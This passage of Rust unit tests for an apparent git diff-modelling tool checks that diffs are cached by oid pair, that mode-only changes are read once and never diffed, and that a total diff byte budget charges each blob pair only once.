        let m = build_model(repo.path(), &base, &head, None, &Options::default()).unwrap();
        // One diff for three paths: the work does not grow with the paths.
        assert_eq!(counts().0, 1, "diff calls");
        let of = |file: usize| -> Vec<(usize, usize, usize, usize)> {
            m.hunks
                .iter()
                .filter(|h| h.file == file)
                .map(|h| (h.old_start, h.old_len, h.new_start, h.new_len))
                .collect()
        };
        assert!(!of(0).is_empty());
        assert_eq!(of(0), of(1));
        assert_eq!(of(0), of(2));
    }

    #[test]
    fn two_different_pairs_are_two_diffs() {
        // The cache key is the pair of oids: the old side alone would reuse the
        // wrong hunks.
        let mut repo = RepoBuilder::new();
        repo.write("a.txt", &text("same", 40, false));
        repo.write("b.txt", &text("same", 40, false));
        let base = repo.commit("base");
        repo.write("a.txt", &text("same", 40, true));
        let mut other = text("same", 40, false);
        other.extend_from_slice(b"appended\n");
        repo.write("b.txt", &other);
        let head = repo.commit("head");
        reset();
        let m = build_model(repo.path(), &base, &head, None, &Options::default()).unwrap();
        assert_eq!(counts().0, 2);
        assert_ne!(m.hunks[0].old_start, m.hunks[1].old_start);
    }

    #[test]
    fn equal_oids_are_read_once_and_not_diffed() {
        // R33: a mode-only change is one blob on both sides. It is read once
        // (to classify it: binary, pointer, non-UTF-8) and never diffed. This
        // test said "read zero times" before R33; that was the defect.
        let s = mode_only();
        reset();
        let m = build_model(s.repo.path(), &s.base, &s.head, None, &Options::default()).unwrap();
        assert_eq!(counts(), (0, 1));
        assert_eq!(m.hunks.len(), 1);
        assert_eq!(m.hunks[0].old_len + m.hunks[0].new_len, 0);
    }

    #[test]
    fn equal_oids_are_not_charged_to_the_diff_budget() {
        // No diff runs for a pair of equal blobs, so a budget of 1 byte does
        // not degrade it: the size cap applies, the diff budget does not.
        let s = eq_classes();
        let opts = Options {
            max_total_diff_bytes: 1,
            ..Options::default()
        };
        let m = build_model(s.repo.path(), &s.base, &s.head, None, &opts).unwrap();
        assert!(
            m.not_analyzed
                .iter()
                .all(|n| n.reason != super::Reason::DiffBudgetExceeded),
            "{:#?}",
            m.not_analyzed
        );
    }

    #[test]
    fn the_budget_counts_each_pair_once() {
        // One pair is about 2 * 40 lines * 12 bytes. A budget of 1.5 pairs
        // covers three paths with the same pair (one charge). A fourth path
        // with another pair needs a second charge and degrades.
        let mut repo = RepoBuilder::new();
        for p in ["a.txt", "b.txt", "c.txt"] {
            repo.write(p, &text("same", 40, false));
        }
        repo.write("d.txt", &text("other", 40, false));
        let base = repo.commit("base");
        for p in ["a.txt", "b.txt", "c.txt"] {
            repo.write(p, &text("same", 40, true));
        }
        repo.write("d.txt", &text("other", 40, true));
        let head = repo.commit("head");
        let pair = (text("same", 40, false).len() + text("same", 40, true).len()) as u64;
        let opts = Options {
            max_total_diff_bytes: pair + pair / 2,
            ..Options::default()
        };
        let m = build_model(repo.path(), &base, &head, None, &opts).unwrap();
        let listed: Vec<_> = m
            .not_analyzed
            .iter()
            .map(|n| (n.path.as_str(), n.reason))
            .collect();
        assert_eq!(listed, [("d.txt", super::Reason::DiffBudgetExceeded)]);
        // a, b, c have line hunks; d has its one zero-line hunk.
        assert_eq!(m.files.len(), 4);
        assert!(m.hunks.iter().filter(|h| h.file < 3).all(|h| h.new_len > 0));
        let d: Vec<_> = m.hunks.iter().filter(|h| h.file == 3).collect();
        assert_eq!(d.len(), 1);
        assert_eq!(d[0].new_len + d[0].old_len, 0);
    }
}
